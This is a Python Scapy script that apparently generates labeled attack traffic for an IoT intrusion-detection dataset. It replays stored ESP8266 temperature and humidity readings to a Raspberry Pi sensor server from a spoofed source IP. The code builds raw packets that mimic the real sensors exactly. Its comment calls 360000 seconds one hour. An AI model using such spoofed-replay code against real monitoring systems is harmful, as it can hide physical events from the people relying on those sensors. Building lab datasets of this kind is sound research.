#!/usr/bin/env python3
"""
mitm_3_scapy_replay.py — Run on VM3 (192.168.1.170)
ROLE: Replay Attack with fake src_ip

Replays historical ESP8266 binary sensor readings using src_ip=192.168.1.202
(non-existent IP — never conflicts with real sensors)

Simulates an attacker who captured real sensor data and replays it
to mask a real physical event (e.g. keep Pi thinking everything is normal).

Pi extractor records as device_202_DDMM.csv → label: Replay_Sensor

Usage: sudo python3 mitm_3_scapy_replay.py
Label: Replay_Sensor
"""

from scapy.all import *
import time
import struct
import random

# ── Config ────────────────────────────────────────────────────────────────────
PI_IP      = "192.168.1.215"
FAKE_IP    = "192.168.1.202"   # non-existent IP → clean labeling
IFACE      = "eth0"
REPLAY_RATE = 10.0              # seconds between replayed packets
DURATION    = 360000             # 1 hour

# Historical readings to replay — real values captured from sensors
# These look completely normal — that is the point of a replay attack
REPLAY_VALUES = [
    # Sensor 116 historical readings
    (22.7, 39.7),
    (22.7, 39.6),
    (22.8, 39.5),
    (22.6, 39.8),
    (22.7, 39.7),
    # Sensor 128 historical readings
    (22.1, 41.6),
    (22.0, 41.7),
    (22.2, 41.5),
    (22.1, 41.6),
    # Sensor 162 historical readings
    (10.1, 54.3),
    (10.0, 54.4),
    (10.2, 54.2),
    (10.1, 54.3),
]


def build_esp8266_packet(temp, hum, sport):
    """
    Build raw TCP packet matching ESP8266 binary POST exactly.
    Identical format to real sensor — indistinguishable by content.
    Only src_ip (202) identifies this as replay traffic.
    """
    temp_int = int(temp * 100)
    hum_int  = max(0, min(65535, int(hum * 100)))
    binary_payload = struct.pack('>hH', temp_int, hum_int)

    # Match ESP8266 HTTP headers exactly
    http_request = (
        f"POST /sensor HTTP/1.1\r\n"
        f"Host: {PI_IP}:5000\r\n"
        f"Content-Type: application/octet-stream\r\n"
        f"Content-Length: 4\r\n"
        f"\r\n"
    ).encode() + binary_payload

    pkt = IP(src=FAKE_IP,      # fake non-existent IP
             dst=PI_IP) / \
          TCP(sport=sport,
              dport=5000,
              flags="PA",      # PSH+ACK — data packet
              seq=random.randint(1000, 9999999)) / \
          Raw(load=http_request)

    return pkt


def main():
    print("=" * 60)
    print("ESP8266 Replay Attack — VM3 (192.168.1.170)")
    print("=" * 60)
    print(f"Fake src IP:  {FAKE_IP} (non-existent)")
    print(f"Target Pi:    {PI_IP}:5000")
    print(f"Format:       ESP8266 binary (struct pack >hH)")
    print(f"Rate:         {REPLAY_RATE}s between packets")
    print(f"Duration:     {DURATION}s")
    print(f"Label:        Replay_Sensor")
    print(f"Output file:  device_202_DDMM.csv (on Pi)")
    print()
    print("Note: replaying historically normal values —")
    print("      content looks legitimate, only src_ip reveals attack")
    print()

    end_time = time.time() + DURATION
    sent     = 0
    idx      = 0

    try:
        while time.time() < end_time:
            temp, hum = REPLAY_VALUES[idx % len(REPLAY_VALUES)]
            sport     = random.randint(49152, 65535)

            pkt = build_esp8266_packet(temp, hum, sport)
            send(pkt, iface=IFACE, verbose=False)
            sent += 1
            idx  += 1

            print(f"[REPLAY] src={FAKE_IP} temp={temp}°C "
                  f"hum={hum}% (packet {sent})")

            time.sleep(REPLAY_RATE + random.uniform(-0.1, 0.1))

    except KeyboardInterrupt:
        print(f"\n[*] Stopped after {sent} packets")

    print(f"[+] Done — replayed {sent} ESP8266 packets")


if __name__ == "__main__":
    main()
